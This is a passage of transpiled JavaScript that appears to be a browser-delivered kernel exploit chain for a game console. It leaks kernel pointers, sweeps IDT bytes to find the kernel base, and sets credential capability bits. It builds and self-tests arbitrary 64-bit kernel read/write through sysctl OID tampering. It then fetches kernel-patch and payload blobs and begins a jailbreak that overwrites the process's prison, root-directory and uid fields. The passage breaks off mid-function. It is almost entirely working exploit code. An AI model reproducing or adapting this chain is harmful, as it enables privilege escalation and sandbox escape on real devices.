            case 139:
              X2 = X1;
              mark("PR-PASSB-TARGET", "x2=" + X2 + " same_copy=1 restore_digits=" + nDga + " probes=" + KB);
              W0 = 0;
              _i52 = 0;
              posA3 = [];
              for (_j6 = 0; _j6 < 4; _j6++) for (_d = 0; _d < dga[_j6]; _d++) posA3.push(_j6);
              for (_j7 = 0; _j7 < posA3.length; _j7++) wnode(_i52++, X2.add32(posA3[_j7]), DUM, false);
              for (_j8 = 0; _j8 < KB; _j8++) wnode(_i52++, X2, SNK, false);
              totB = (RED + KB) % 4294967296;
              subB = (4294967296 - totB) % 4294967296;
              dB = [subB & 255, subB >>> 8 & 255, subB >>> 16 & 255, subB >>> 24 & 255];
              nB = dB[0] + dB[1] + dB[2] + dB[3];
              mark("PR-RESTOREB", "passB subtracted " + totB + " sub=0x" + subB.toString(16) + " digits=" + dB.join(",") + " nodes=" + nB);
              if (check("pr-restoreb-bounded", nB >= 1 && nB <= 1020, "n=" + nB + " min=1 max=1020 unterminated_if=0")) {
                _context0.n = 140;
                break;
              }
              mark("REFUSING-TO-ARM", "reason=passb-restore-empty");
              return _context0.a(2);
            case 140:
              pb = [];
              for (_j9 = 0; _j9 < 4; _j9++) for (_d2 = 0; _d2 < dB[_j9]; _d2++) pb.push(_j9);
              for (_j0 = 0; _j0 < pb.length; _j0++) wnode(_i52++, X2.add32(pb[_j0]), DUM, _j0 === pb.length - 1);
              mB = runChain(_i52, "passB");
              if (!(mB === null)) {
                _context0.n = 141;
                break;
              }
              return _context0.a(2);
            case 141:
              if (fireOk("passB")) {
                _context0.n = 142;
                break;
              }
              return _context0.a(2);
            case 142:
              if (!(mB <= 0)) {
                _context0.n = 144;
                break;
              }
              mark("PR-PASSB-NOCROSS", "remainder never crossed -- k may be off by one, or the two threads' td_proc differ");
              if (!retryBenign("passB-nocross")) {
                _context0.n = 143;
                break;
              }
              return _context0.a(2);
            case 143:
              check("POINTER-READ", false, "pass B found no crossing");
              return _context0.a(2);
            case 144:
              R = KB - mB + 1;
              W0 = (kA - 1) * PAIR + R;
              mark("PR-PASSB", "m=" + mB + " -> R=" + R + "  => low dword = " + W0 + " (0x" + (W0 >>> 0).toString(16) + ")");
              UCRED = new int64(W0 >>> 0, CT1.hi >>> 0);
              mark("PR-UCRED", "ucred = " + UCRED + "  (high dword taken from the leaked curthread prefix 0x" + (CT1.hi >>> 0).toString(16) + ")");
              check("pointer-read-shape-ok", W0 >>> 0 !== 0 && (W0 >>> 0 & 7) === 0, "low=0x" + (W0 >>> 0).toString(16) + " 8-byte aligned=" + ((W0 >>> 0 & 7) === 0));
              clearRetry();
              if (!PROBE_MODE) {
                _context0.n = 145;
                break;
              }
              mark("PROBE-DONE", "leak primitive validated on this FW - kernel bug is ALIVE; stopping before any kernel write");
              return _context0.a(2);
            case 145:
              IDT = new int64(6656, 4294967168);
              GATE_SZ = 16;
              RVA_RSVD = off.k_idt_rsvd;
              STEPMAG = 16777216;
              SWEEP = params.get("sweep") ? parseInt(params.get("sweep"), 10) : 256;
              B = {};
              JOBS = [{
                n: "b0",
                j: 0,
                g: 22,
                want: null,
                low: function low() {
                  return 0;
                }
              }, {
                n: "b1",
                j: 1,
                g: 24,
                want: null,
                low: function low() {
                  return B.b0 << 16 >>> 0;
                }
              }, {
                n: "b3",
                j: 3,
                g: 25,
                want: 0,
                low: function low() {
                  return (32 << 16 | B.b1 << 8 | B.b0) >>> 0;
                }
              }, {
                n: "b5",
                j: 5,
                g: 26,
                want: 142,
                low: function low() {
                  return 32;
                }
              }, {
                n: "b6",
                j: 6,
                g: 27,
                want: null,
                low: function low() {
                  return 9306112;
                }
              }, {
                n: "b7",
                j: 7,
                g: 31,
                want: null,
                low: function low() {
                  return (B.b6 << 16 | 36352) >>> 0;
                }
              }, {
                n: "b6d",
                j: 6,
                g: 20,
                want: null,
                low: function low() {
                  return 9306112;
                }
              }, {
                n: "b7d",
                j: 7,
                g: 15,
                want: null,
                low: function low() {
                  return (B.b6 << 16 | 36352) >>> 0;
                }
              }];
              NJ = JOBS.length, NEED = NJ * SWEEP * 2;
              mark("ANCHOR-PLAN", "idt=" + IDT + " rsvd_rva=0x" + RVA_RSVD.toString(16) + " jobs=" + NJ + " sweep=" + SWEEP + " nodes=" + NEED + " gates=" + JOBS.map(function (q) {
                return q.g;
              }).join(",") + " armings_so_far=" + armCount);
              if (check("anchor-nodes-bounded", NEED <= MAXN && SWEEP >= 8 && SWEEP <= 1024, "need=" + NEED + " arena=" + MAXN + " sweep=" + SWEEP)) {
                _context0.n = 146;
                break;
              }
              return _context0.a(2);
            case 146:
              lo = 16777216, hi = -1;
              for (q = 0; q < NJ; q++) {
                _o3 = JOBS[q].g * GATE_SZ + JOBS[q].j;
                if (_o3 - 3 < lo) lo = _o3 - 3;
                if (_o3 + 3 > hi) hi = _o3 + 3;
              }
              if (check("anchor-inside-idt", lo >= 0 && hi < 4096, "lo=+0x" + lo.toString(16) + " hi=+0x" + hi.toString(16) + " limit=0x1000")) {
                _context0.n = 147;
                break;
              }
              return _context0.a(2);
            case 147:
              mark("ANCHOR-SPAN", "from=" + IDT.add32(lo) + " to=" + IDT.add32(hi) + " gates=15,20-27,31 reserved=1");
              anAb = new ArrayBuffer(4 * NJ * SWEEP);
              keepAlive2.push(anAb);
              anDv = new DataView(anAb), anAd = bufAddr(anAb);
              for (_i53 = 0; _i53 < NJ * SWEEP; _i53++) anDv.setInt32(_i53 * 4, 1073741824, true);
              _idx = 0;
              for (_q = 0; _q < NJ; _q++) {
                _o4 = JOBS[_q].g * GATE_SZ + JOBS[_q].j;
                stepAd = IDT.add32(_o4);
                probeAd = IDT.add32(_o4 - 3);
                for (_k15 = 0; _k15 < SWEEP; _k15++) {
                  wnode(_idx++, stepAd, DUM, false);
                  wnode(_idx++, probeAd, anAd.add32((_q * SWEEP + _k15) * 4), false);
                }
              }
              put(nodeDv, (_idx - 1) * NODE_SZ + 48, 0);
              if (!(runChain(_idx, "anchor-sweep") === null)) {
                _context0.n = 148;
                break;
              }
              return _context0.a(2);
            case 148:
              if (fireOk("anchor-sweep")) {
                _context0.n = 149;
                break;
              }
              return _context0.a(2);
            case 149:
              bad = 0;
              for (_q2 = 0; _q2 < NJ; _q2++) {
                J = JOBS[_q2];
                obs = "", ones = 0, edge = -1;
                for (_k16 = 0; _k16 < SWEEP; _k16++) {
                  _f2 = 1073741824 - anDv.getInt32((_q2 * SWEEP + _k16) * 4, true) > 0;
                  obs += _f2 ? "1" : "0";
                  if (_f2) ones++;
                  if (_k16 > 0 && obs.charCodeAt(_k16) !== obs.charCodeAt(_k16 - 1) && edge < 0) edge = _k16;
                }
                low = J.low();
                _d3 = decodeByte(obs, low);
                B[J.n] = _d3.b;
                if (_d3.b < 0 || _d3.n !== 1) bad++;
                mark("ANCHOR-BYTE", J.n + " gate=" + J.g + " j=" + J.j + " low=0x" + low.toString(16) + " ones=" + ones + " edge=" + edge + " cands=" + _d3.n + " val=" + (_d3.b < 0 ? "NO-MATCH" : "0x" + _d3.b.toString(16)));
                if (J.want !== null) check("anchor-control-" + J.n, _d3.b === J.want, "want=0x" + J.want.toString(16) + " got=" + (_d3.b < 0 ? "none" : "0x" + _d3.b.toString(16)));
              }
              if (check("anchor-every-byte-unique", bad === 0, "nomatch=" + bad + " jobs=" + NJ)) {
                _context0.n = 150;
                break;
              }
              return _context0.a(2);
            case 150:
              check("anchor-duplicates-agree", B.b6 === B.b6d && B.b7 === B.b7d, "b6=0x" + B.b6.toString(16) + " b6d=0x" + B.b6d.toString(16) + " b7=0x" + B.b7.toString(16) + " b7d=0x" + B.b7d.toString(16));
              handlerLo = (B.b7 << 24 >>> 0) + (B.b6 << 16 >>> 0) + (B.b1 << 8) + B.b0 >>> 0;
              kbLo = handlerLo - RVA_RSVD >>> 0;
              KBASE = new int64(kbLo, 4294967295);
              mark("ANCHOR-HANDLER", "handler=0xffffffff" + handlerLo.toString(16).padStart(8, "0") + " rva=0x" + RVA_RSVD.toString(16) + " b7=0x" + B.b7.toString(16) + " b6=0x" + B.b6.toString(16) + " b1=0x" + B.b1.toString(16) + " b0=0x" + B.b0.toString(16));
              kbAligned = (kbLo & 16383) === 0;
              check("ANCHOR-KERNEL-BASE", kbAligned, "kernel_base=" + KBASE + " aligned0x4000=" + (kbAligned ? 1 : 0) + " low=0x" + kbLo.toString(16));
              mark("ANCHOR-VERDICT", "fw=" + fwKey + " kernel_base=" + KBASE + " armings=" + armCount + " curthread=" + CT1 + " verdict=" + (kbAligned ? "ANCHORED" : "REJECTED") + (kbAligned ? " next=kfile" : " reason=not_0x4000_aligned"));
              if (kbAligned) {
                _context0.n = 151;
                break;
              }
              allDone = true;
              return _context0.a(2);
            case 151:
              OID = KBASE.add32(off.k_oid_kern_file);
              O_NUM = OID.add32(16);
              O_VIS = OID.add32(80);
              O_RAN = OID.add32(84);
              KERN_FILE_NUM = 15;
              ONUM_N = params.get("onum") ? parseInt(params.get("onum"), 10) : 64;
              mark("KF-TARGETS", "oid=" + OID + " oid_number=" + O_NUM + " vis=" + O_VIS + " ran=" + O_RAN);
              CAPS_B = UCRED.add32(103);
              CAPS_PR = UCRED.add32(100);
              CAPS_TARGET = 96;
              CAPS_RESTORE = params.get("caprestore") === "1";
              mark("CAPS-TARGET", "ucred=" + UCRED + " caps0=" + UCRED.add32(96) + " byte=" + CAPS_B + " probe=" + CAPS_PR + " want_bit=62 target=0x" + CAPS_TARGET.toString(16));
              mf1 = multiFire([{
                kind: "sweep",
                step: CAPS_B,
                probe: CAPS_PR,
                low: 0
              }, {
                kind: "oracle",
                addr: O_NUM,
                n: ONUM_N
              }], "caps-byte+oid_number");
              if (!(mf1 === null)) {
                _context0.n = 152;
                break;
              }
              return _context0.a(2);
            case 152:
              cb = mf1[0], on = mf1[1];
              bLo = cb.b - 1 & 255, bHi = cb.b;
              setLo = (bLo & 64) !== 0, setHi = (bHi & 64) !== 0;
              mark("CAPS-BYTE", "b=" + (cb.b < 0 ? "NO-MATCH" : "0x" + cb.b.toString(16)) + " cands=" + cb.n + " true_in={0x" + bLo.toString(16) + ",0x" + bHi.toString(16) + "} bit62_lo=" + (setLo ? 1 : 0) + " bit62_hi=" + (setHi ? 1 : 0));
              if (check("caps-byte-decoded", cb.b >= 0 && cb.n === 1, "b=" + cb.b + " cands=" + cb.n)) {
                _context0.n = 153;
                break;
              }
              return _context0.a(2);
            case 153:
              capsWrote = 0, capsSkip = "", capsPend = 0;
              if (!(setLo && setHi)) {
                _context0.n = 154;
                break;
              }
              capsSkip = "already-set";
              mark("CAPS-SKIP", "bit62 set for both candidates -- no write");
              _context0.n = 157;
              break;
            case 154:
              if (!(params.get("nocaps") === "1")) {
                _context0.n = 155;
                break;
              }
              capsSkip = "opted-out";
              mark("CAPS-SKIP", "?nocaps=1 -- read-only, gate 2 stays closed");
              _context0.n = 157;
              break;
            case 155:
              dN = bHi + 1 & 255;
              fin2 = [bHi - dN & 255, bLo - dN & 255, bHi - dN - 1 & 255, bLo - dN - 1 & 255];
              allSet = fin2.every(function (v2) {
                return (v2 & 64) !== 0;
              });
              mark("CAPS-PLAN", "decrement " + CAPS_B + " by " + dN + " -> final in {" + fin2.map(function (v2) {
                return "0x" + v2.toString(16);
              }).join(",") + "} all_bit62=" + (allSet ? 1 : 0) + " wraps=1");
              if (check("caps-plan-ok", dN > 0 && dN <= 256 && allSet, "n=" + dN + " finals=" + fin2.join(","))) {
                _context0.n = 156;
                break;
              }
              return _context0.a(2);
            case 156:
              capsPend = dN;
            case 157:
              IPV6_TCLASS = 61, KF_MARK = 65;
              kfSock = sc2(SYS.socket, AF_INET62, SOCK_DGRAM2, 0).i32;
              if (kfSock >= 0) {
                opened.push(kfSock);
                _tAb = new ArrayBuffer(4);
                keepAlive2.push(_tAb);
                _tDv = new DataView(_tAb);
                _tDv.setInt32(0, KF_MARK, true);
                sc2(SYS.setsockopt, kfSock, IPPROTO_IPV62, IPV6_TCLASS, bufAddr(_tAb), 4);
              }
              if (check("kf-target-socket", kfSock >= 0, "fd=" + kfSock + " tclass=0x" + KF_MARK.toString(16))) {
                _context0.n = 158;
                break;
              }
              return _context0.a(2);
            case 158:
              mibAb = new ArrayBuffer(8);
              keepAlive2.push(mibAb);
              mibDv = new DataView(mibAb), mibAd = bufAddr(mibAb);
              mibDv.setInt32(0, 1, true);
              mibDv.setInt32(4, KERN_FILE_NUM, true);
              KF_BYTES = 1 << 20;
              kfAb = new ArrayBuffer(KF_BYTES);
              keepAlive2.push(kfAb);
              kfDv = new DataView(kfAb), kfAd = bufAddr(kfAb);
              olAb = new ArrayBuffer(8);
              keepAlive2.push(olAb);
              olDv = new DataView(olAb), olAd = bufAddr(olAb);
              base0 = kernFile(false, "baseline");
              check("kf-baseline-is-enoent", base0.rv < 0 && base0.err === 2, "rv=" + base0.rv + " errno=" + base0.err + " want=-1/2");
              mark("KF-OIDNUM", "addr=" + O_NUM + " n=" + ONUM_N + " m=" + on.m + " v=" + on.v + " want=" + KERN_FILE_NUM);
              if (check("KF-ANCHOR-CONFIRMED", on.v === KERN_FILE_NUM, "oid_number=" + on.v + " want=" + KERN_FILE_NUM + " kernel_base=" + KBASE)) {
                _context0.n = 159;
                break;
              }
              return _context0.a(2);
            case 159:
              curNum = KERN_FILE_NUM - ONUM_N >>> 0;
              pNum = planSub(curNum, curNum - KERN_FILE_NUM >>> 0);
              mark("KF-RESTORE-PLAN", "cur=0x" + curNum.toString(16) + " digits=" + pNum.d.join(",") + " nodes=" + pNum.n + " clean=" + (pNum.clean ? 1 : 0));
              if (check("kf-restore-clean", pNum.clean && pNum.n <= 1020, "nodes=" + pNum.n + " clean=" + (pNum.clean ? 1 : 0))) {
                _context0.n = 160;
                break;
              }
              return _context0.a(2);
            case 160:
              _i54 = emitSub(O_NUM, 0, pNum);
              wnode(_i54++, O_VIS, DUM, false);
              for (_q3 = 0; _q3 < capsPend; _q3++) wnode(_i54++, CAPS_B, DUM, false);
              put(nodeDv, (_i54 - 1) * NODE_SZ + 48, 0);
              mark("KF-WRITE", "restore_oid_number=" + pNum.n + " unhide=1 caps=" + capsPend + " total=" + _i54);
              if (!(runChain(_i54, "restore+unhide+caps") === null)) {
                _context0.n = 161;
                break;
              }
              return _context0.a(2);
            case 161:
              if (fireOk("restore+unhide+caps")) {
                _context0.n = 162;
                break;
              }
              if (lastFire.n0 === 1) {
                capsWrote = capsPend;
                mark("CAPS-WROTE-UNVERIFIED", "caps=" + capsPend + " f_socket=" + lastFire.fsock);
              }
              return _context0.a(2);
            case 162:
              capsWrote = capsPend;
              mark("CAPS-DONE", "wrote=" + capsWrote + " skip=" + (capsSkip || "none") + " armings=" + armCount);
              after = kernFile(false, "after-unhide");
              got = after.rv === 0 ? kernFile(true, "with-buffer") : null;
              capsLive = after.rv === 0;
              A_OID = KBASE.add32(off.k_oid_maxfilesperproc);
              A2_OID = KBASE.add32(off.k_oid_maxprocperuid);
              B_OID = KBASE.add32(off.k_oid_maxfiles);
              A_ARG1_CUR = KBASE.add32(off.k_arg1_maxfilesperproc);
              A2_ARG1_CUR = KBASE.add32(off.k_arg1_maxprocperuid);
              B_ARG1 = B_OID.add32(24);
              mark("KRW-OIDS", "A(1,27)=" + A_OID + " A2(1,28)=" + A2_OID + " B(1,7)=" + B_OID + " &B.arg1=" + B_ARG1 + " capsLive=" + (capsLive ? 1 : 0));
              posA = planLow(A_ARG1_CUR, B_ARG1);
              posA2 = planLow(A2_ARG1_CUR, B_ARG1.add32(4));
              mark("KRW-PLAN", "posA=" + (posA ? posA.length : "REFUSED") + " posA2=" + (posA2 ? posA2.length : "REFUSED"));
              planOk = capsLive && !!posA && !!posA2;
              if (check("krw-plan-ok", planOk, planOk ? "" : "capsLive=" + (capsLive ? 1 : 0) + " posA=" + (posA ? posA.length : "null") + " posA2=" + (posA2 ? posA2.length : "null"))) {
                _context0.n = 163;
                break;
              }
              allDone = true;
              _context0.n = 187;
              break;
            case 163:
              _i55 = 0;
              wnode(_i55++, A_OID.add32(80), DUM, false);
              wnode(_i55++, A2_OID.add32(80), DUM, false);
              wnode(_i55++, B_OID.add32(80), DUM, false);
              for (_k17 = 0; _k17 < posA.length; _k17++) wnode(_i55++, A_OID.add32(24 + posA[_k17]), DUM, false);
              for (_k18 = 0; _k18 < posA2.length; _k18++) wnode(_i55++, A2_OID.add32(24 + posA2[_k18]), DUM, false);
              put(nodeDv, (_i55 - 1) * NODE_SZ + 48, 0);
              mark("KRW-FIRE", "nodes=" + _i55 + " (3 unhide + " + posA.length + " A + " + posA2.length + " A2)");
              if (check("krw-fire-bounded", _i55 > 0 && _i55 <= MAXN, "nodes=" + _i55)) {
                _context0.n = 164;
                break;
              }
              allDone = true;
              _context0.n = 187;
              break;
            case 164:
              if (!(runChain(_i55, "krw-setup") === null)) {
                _context0.n = 165;
                break;
              }
              allDone = true;
              _context0.n = 187;
              break;
            case 165:
              if (fireOk("krw-setup")) {
                _context0.n = 166;
                break;
              }
              allDone = true;
              _context0.n = 187;
              break;
            case 166:
              kMib = function kMib(a, b) {
                kmDv.setInt32(0, a, true);
                kmDv.setInt32(4, b, true);
              }, kSysRead = function kSysRead(a, b) {
                kMib(a, b);
                klDv.setInt32(0, 4, true);
                klDv.setInt32(4, 0, true);
                koDv.setInt32(0, 0, true);
                var r = sc2(SYS.sysctl, kmAd, 2, koAd, klAd, 0, 0).i32;
                var er = r < 0 ? errno() : 0;
                var vl = koDv.getInt32(0, true);
                return {
                  rv: r,
                  err: er,
                  val: vl
                };
              }, kSysWrite = function kSysWrite(a, b, v2) {
                kMib(a, b);
                knDv.setInt32(0, v2 | 0, true);
                var r = sc2(SYS.sysctl, kmAd, 2, 0, 0, knAd, 4).i32;
                var er = r < 0 ? errno() : 0;
                return {
                  rv: r,
                  err: er
                };
              }, steer = function steer(X) {
                kSysWrite(1, 27, X.low | 0);
                kSysWrite(1, 28, X.hi | 0);
              }, kread32 = function kread32(X) {
                steer(X);
                return kSysRead(1, 7).val >>> 0;
              }, kwrite32 = function kwrite32(X, v2) {
                steer(X);
                return kSysWrite(1, 7, v2 | 0).rv;
              }, read82 = function read82(X) {
                var lo = kread32(X),
                  hi = kread32(X.add32(4));
                return new int64(lo >>> 0, hi >>> 0);
              }, write82 = function write82(X, V) {
                kwrite32(X, V.low | 0);
                kwrite32(X.add32(4), V.hi | 0);
              };
              kmAb = new ArrayBuffer(8);
              keepAlive2.push(kmAb);
              kmDv = new DataView(kmAb), kmAd = bufAddr(kmAb);
              koAb = new ArrayBuffer(4);
              keepAlive2.push(koAb);
              koDv = new DataView(koAb), koAd = bufAddr(koAb);
              knAb = new ArrayBuffer(4);
              keepAlive2.push(knAb);
              knDv = new DataView(knAb), knAd = bufAddr(knAb);
              klAb = new ArrayBuffer(8);
              keepAlive2.push(klAb);
              klDv = new DataView(klAb), klAd = bufAddr(klAb);
              t1 = kread32(A_OID.add32(16));
              mark("KRW-T1-READ32-IMG", "*(A_oid+0x10)=" + t1 + " want=27");
              check("krw-read32-image", t1 === 27, "got=" + t1);
              t2 = read82(A_OID.add32(16));
              t2ok = t2.low >>> 0 === 27 && t2.hi >>> 0 === 3221487618;
              mark("KRW-T2-READ8-IMG", "*(A_oid+0x10)=" + t2 + " want=lo:27 hi:0xc0040002");
              check("krw-read8-image", t2ok, "got=" + t2);
              _uidNow = sc2(SYS.getuid).i32 >>> 0;
              t3 = kread32(UCRED.add32(4));
              mark("KRW-T3-READ32-HEAP", "*(ucred+0x04)=cr_uid=" + t3 + " getuid=" + _uidNow);
              check("krw-read32-heap", t3 === _uidNow, "cr_uid=" + t3 + " getuid=" + _uidNow);
              mark("KRW-T3B-READ8-HEAP", "read8(ucred)=" + read82(UCRED));
              SCR4 = KBASE.add32(off.k_arg1_maxfiles);
              o4 = kread32(SCR4);
              kwrite32(SCR4, 1094861636);
              r4 = kread32(SCR4);
              kwrite32(SCR4, o4 | 0);
              b4 = kread32(SCR4);
              mark("KRW-T4-WRITE32", "orig=" + o4 + " wrote=0x41424344 readback=0x" + r4.toString(16) + " restored=" + b4);
              check("krw-write32", r4 === 1094861636 && b4 === o4, "readback=0x" + r4.toString(16) + " restored=" + b4);
              SCR8 = KBASE.add32(off.k_oid_maxfiles + 32);
              o8 = read82(SCR8);
              MAGIC8 = new int64(3735928559, 287454020);
              write82(SCR8, MAGIC8);
              r8 = read82(SCR8);
              write82(SCR8, o8);
              b8 = read82(SCR8);
              t5ok = r8.low >>> 0 === 3735928559 && r8.hi >>> 0 === 287454020 && b8.low >>> 0 === o8.low >>> 0 && b8.hi >>> 0 === o8.hi >>> 0;
              mark("KRW-T5-WRITE64", "orig=" + o8 + " wrote=" + MAGIC8 + " readback=" + r8 + " restored=" + b8);
              check("krw-write64", t5ok, "readback=" + r8 + " restored=" + b8);
              mark("KRW-VERDICT", "fw=" + fwKey + " kernel_base=" + KBASE + " read32=" + (t1 === 27 ? 1 : 0) + " read8=" + (t2ok ? 1 : 0) + " heap=" + (t3 === _uidNow ? 1 : 0) + " write32=" + (r4 === 1094861636 ? 1 : 0) + " write64=" + (t5ok ? 1 : 0) + " armings=" + armCount + "  ** full 64-bit arbitrary kernel R/W, syscall speed, 0 armings **");
              mark("KRW-API", "read8/write8/kread32/kwrite32 ready -- drop into the lapse/poops jailbreak stages (sysent hijack -> kpatch -> payload)");
              krwOk = t1 === 27 && t2ok && t3 === _uidNow && r4 === 1094861636 && t5ok;
              mark("EG-GATE", "krwOk=" + (krwOk ? 1 : 0) + " jb=" + (DO_JB ? 1 : 0) + " patch=" + (DO_PATCH ? 1 : 0) + " payload=" + (DO_PAYLOAD ? 1 : 0));
              if (check("eg-krw-ok", krwOk, "krwOk=" + (krwOk ? 1 : 0) + " (endgame needs all 5 KRW self-tests to pass)")) {
                _context0.n = 167;
                break;
              }
              allDone = true;
              _context0.n = 187;
              break;
            case 167:
              kview = function kview(base) {
                return {
                  getBInt: function getBInt(o) {
                    return read82(base.add32(o));
                  },
                  setBInt: function setBInt(o, v2) {
                    return write82(base.add32(o), v2);
                  },
                  getInt32: function getInt32(o) {
                    return kread32(base.add32(o)) | 0;
                  },
                  setInt32: function setInt32(o, v2) {
                    kwrite32(base.add32(o), v2 | 0);
                  }
                };
              }, findStub = function findStub(num3) {
                for (var _o5 = 0; _o5 < off.k_scan_stage1; _o5 += 16) {
                  var _v3 = p.read8(libkernelBase.add32(_o5));
                  if ((_v3.low & 16777215) !== 12633928 || _v3.hi >>> 24 !== 73) continue;
                  if ((_v3.low >>> 24 | (_v3.hi & 16777215) << 8) >>> 0 === num3) return libkernelBase.add32(_o5);
                }
                return null;
              };
              sameI64 = function sameI64(a, b) {
                return a.low >>> 0 === b.low >>> 0 && a.hi >>> 0 === b.hi >>> 0;
              };
              kptr = function kptr(v2) {
                return !!v2 && v2.hi >>> 0 >= 4294901760;
              };
              NEG1 = new int64(4294967295, 4294967295);
              stSetuid = findStub(23), stGeteuid = findStub(25), stOpen = findStub(5);
              jbDone = false, kpDone = false, plDone = false, jbUcred = null;
              jbSaved = null, jbRestored = false;
              kpatchBlob = null, payloadBlob = null;
              SITES = [];
              if (!DO_PATCH) {
                _context0.n = 179;
                break;
              }
              _context0.p = 168;
              _context0.n = 169;
              return fetch(KPATCH_FILE);
            case 169:
              _r = _context0.v;
              if (!_r.ok) {
                _context0.n = 171;
                break;
              }
              _t22 = Uint8Array;
              _context0.n = 170;
              return _r.arrayBuffer();
            case 170:
              _t23 = _context0.v;
              kpatchBlob = new _t22(_t23);
            case 171:
              _context0.n = 173;
              break;
            case 172:
              _context0.p = 172;
              _t24 = _context0.v;
              mark("KPATCH-FETCH-THREW", _t24 && _t24.message || String(_t24));
            case 173:
              if (!kpatchBlob) {
                _context0.n = 178;
                break;
              }
              i2 = 0;
            case 174:
              if (!(i2 + 7 <= kpatchBlob.length)) {
                _context0.n = 178;
                break;
              }
              if (!(kpatchBlob[i2] !== 198 || kpatchBlob[i2 + 1] !== 129)) {
                _context0.n = 175;
                break;
              }
              return _context0.a(3, 177);
            case 175:
              if (!(kpatchBlob[i2 + 6] !== 235)) {
                _context0.n = 176;
                break;
              }
              return _context0.a(3, 177);
            case 176:
              SITES.push((kpatchBlob[i2 + 2] | kpatchBlob[i2 + 3] << 8 | kpatchBlob[i2 + 4] << 16 | kpatchBlob[i2 + 5] << 24) >>> 0);
            case 177:
              i2++;
              _context0.n = 174;
              break;
            case 178:
              mark("KPATCH-BLOB", "file=" + KPATCH_FILE + " bytes=" + (kpatchBlob ? kpatchBlob.length : 0) + " sites=" + SITES.length);
            case 179:
              if (!DO_PAYLOAD) {
                _context0.n = 186;
                break;
              }
              _context0.p = 180;
              _context0.n = 181;
              return fetch(PAYLOAD_FILE);
            case 181:
              _r2 = _context0.v;
              if (!_r2.ok) {
                _context0.n = 183;
                break;
              }
              _t25 = Uint8Array;
              _context0.n = 182;
              return _r2.arrayBuffer();
            case 182:
              _t26 = _context0.v;
              payloadBlob = new _t25(_t26);
            case 183:
              _context0.n = 185;
              break;
            case 184:
              _context0.p = 184;
              _t27 = _context0.v;
              mark("PAYLOAD-FETCH-THREW", _t27 && _t27.message || String(_t27));
            case 185:
              mark("PAYLOAD-BLOB", "file=" + PAYLOAD_FILE + " bytes=" + (payloadBlob ? payloadBlob.length : 0) + " head=" + (payloadBlob ? payloadBlob[0] === 233 ? "e9-ok" : "NOT-e9" : "none"));
            case 186:
              if (DO_JB) {
                P_UCRED = 64, P_FD = 72, TD_PROC = 8;
                CR_UID = 4, CR_RUID = 8, CR_SVUID = 12, CR_NGROUPS = 16;
                CR_RGID = 20, CR_PRISON = 48, CR_SCECAPS1 = 96, CR_SCECAPS0 = 104;
                FD_RDIR = 16, FD_JDIR = 24;
                curproc = read82(CT1.add32(TD_PROC));
                jbUcred = kptr(curproc) ? read82(curproc.add32(P_UCRED)) : null;
                pFd = kptr(curproc) ? read82(curproc.add32(P_FD)) : null;
                prison0 = KBASE.add32(off.k_prison0);
                rootvn = read82(KBASE.add32(off.k_rootvnode));
                mark("JB-SOURCES", "curproc=" + curproc + " ucred=" + jbUcred + " krwUcred=" + UCRED + " p_fd=" + pFd + " prison0=" + prison0 + " rootvnode=" + rootvn);
                srcOk = kptr(curproc) && kptr(jbUcred) && kptr(pFd) && kptr(rootvn) && sameI64(jbUcred, UCRED);
                if (check("jb-sources-are-kernel-pointers", srcOk, "curproc=" + curproc + " ucred=" + jbUcred + " pfd=" + pFd + " rootvn=" + rootvn)) {
                  uidBefore = sc2(SYS.getuid).i32;
                  probePaths = ["/", "/system", "/mini-syscore.elf"];
                  before = [];
                  if (stOpen) {
                    _iterator13 = _createForOfIteratorHelper(probePaths);
                    try {
                      for (_iterator13.s(); !(_step13 = _iterator13.n()).done;) {
                        pth = _step13.value;
                        pab = new ArrayBuffer(pth.length + 1);
                        keepAlive2.push(pab);
                        pu8 = new Uint8Array(pab);
                        for (_i56 = 0; _i56 < pth.length; _i56++) pu8[_i56] = pth.charCodeAt(_i56);
                        _fd9 = callAddr(stOpen, [bufAddr(pab), 0, 0]).i32;
                        before.push(pth + "=" + _fd9);
                        if (_fd9 >= 0) sc2(SYS.close, _fd9);
                      }
                    } catch (err) {
                      _iterator13.e(err);
                    } finally {
                      _iterator13.f();
                    }
                  }
                  mark("JB-PRECHECK", "getuid=" + uidBefore + " sandbox=[" + before.join(" ") + "]");
                  U = kview(jbUcred), F = kview(pFd);
                  jbSaved = {
                    U: U,
                    F: F,
                    ucred: jbUcred,
                    fd: pFd,
                    prison: U.getBInt(CR_PRISON),
                    rdir: F.getBInt(FD_RDIR),
                    jdir: F.getBInt(FD_JDIR),
                    caps1: U.getBInt(CR_SCECAPS1),
                    caps0: U.getBInt(CR_SCECAPS0),
                    uid: U.getInt32(CR_UID),
                    ruid: U.getInt32(CR_RUID),
                    svuid: U.getInt32(CR_SVUID),
                    ngroups: U.getInt32(CR_NGROUPS),
                    rgid: U.getInt32(CR_RGID),
                    off: {
                      CR_UID: CR_UID,
                      CR_RUID: CR_RUID,
                      CR_SVUID: CR_SVUID,
                      CR_NGROUPS: CR_NGROUPS,
                      CR_RGID: CR_RGID,
                      CR_PRISON: CR_PRISON,
                      CR_SCECAPS1: CR_SCECAPS1,
                      CR_SCECAPS0: CR_SCECAPS0,
                      FD_RDIR: FD_RDIR,
                      FD_JDIR: FD_JDIR
                    }
                  };
                  mark("JB-SAVED", "prison=" + jbSaved.prison + " rdir=" + jbSaved.rdir + " jdir=" + jbSaved.jdir + " uid=" + jbSaved.uid + " caps=" + jbSaved.caps1 + "/" + jbSaved.caps0 + "  (refcounted handles -- restoring these is what keeps fdescfree/crfree balanced at process exit)");
                  jbRestoreHook = function jbRestoreHook(why) {
                    if (jbRestored) return true;
                    F.setBInt(FD_RDIR, jbSaved.rdir);
                    F.setBInt(FD_JDIR, jbSaved.jdir);
                    U.setBInt(CR_PRISON, jbSaved.prison);
                    U.setBInt(CR_SCECAPS1, jbSaved.caps1);
                    U.setBInt(CR_SCECAPS0, jbSaved.caps0);
                    U.setInt32(CR_UID, jbSaved.uid);
                    U.setInt32(CR_RUID, jbSaved.ruid);
                    U.setInt32(CR_SVUID, jbSaved.svuid);
                    U.setInt32(CR_NGROUPS, jbSaved.ngroups);
                    U.setInt32(CR_RGID, jbSaved.rgid);
                    var okRdir = sameI64(F.getBInt(FD_RDIR), jbSaved.rdir);
                    var okJdir = sameI64(F.getBInt(FD_JDIR), jbSaved.jdir);
                    var okPr = sameI64(U.getBInt(CR_PRISON), jbSaved.prison);
                    var okAll = okRdir && okJdir && okPr;
